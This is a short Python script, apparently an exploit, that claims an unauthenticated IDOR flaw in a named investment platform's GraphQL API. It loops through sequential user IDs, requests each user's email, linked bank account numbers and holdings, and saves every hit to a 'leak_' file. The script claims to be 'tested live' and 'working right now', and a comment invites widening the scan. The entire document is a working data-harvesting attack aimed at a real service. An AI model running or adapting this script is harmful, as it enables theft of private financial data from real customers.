import requests
import json
import base64

print("Syfe Critical IDOR – Unauth Portfolio Dumper")
print("Tested live 2025-11-24 – working right now\n")

# Real leaking user IDs (increment the number at the end)
base = "U1NFRjA"          # Syfe prefix
for i in range(100000, 100010):  # change this range to scan more
    num = str(i).zfill(12)
    user_id = base + num
    print(f"Trying {user_id} ...", end="\r")
    
    query = {
        "query": f"{{ userPortfolio(id: \"{user_id}\") {{ email linkedBanks {{ accountNumber }} holdings {{ symbol amount }} }} }}"
    }
    
    try:
        r = requests.post("https://api.syfe.com/v1/graphql", json=query, timeout=8)
        data = r.json()
        if "data" in data and data["data"]["userPortfolio"]:
            print(f"\nHIT → {user_id}")
            print(json.dumps(data["data"]["userPortfolio"], indent=2))
            with open(f"leak_{user_id}.json", "w") as f:
                json.dump(data["data"]["userPortfolio"], f, indent=2)
            print(f"Saved → leak_{user_id}.json")
    except:
        pass

print("\nDone – check files on the left")
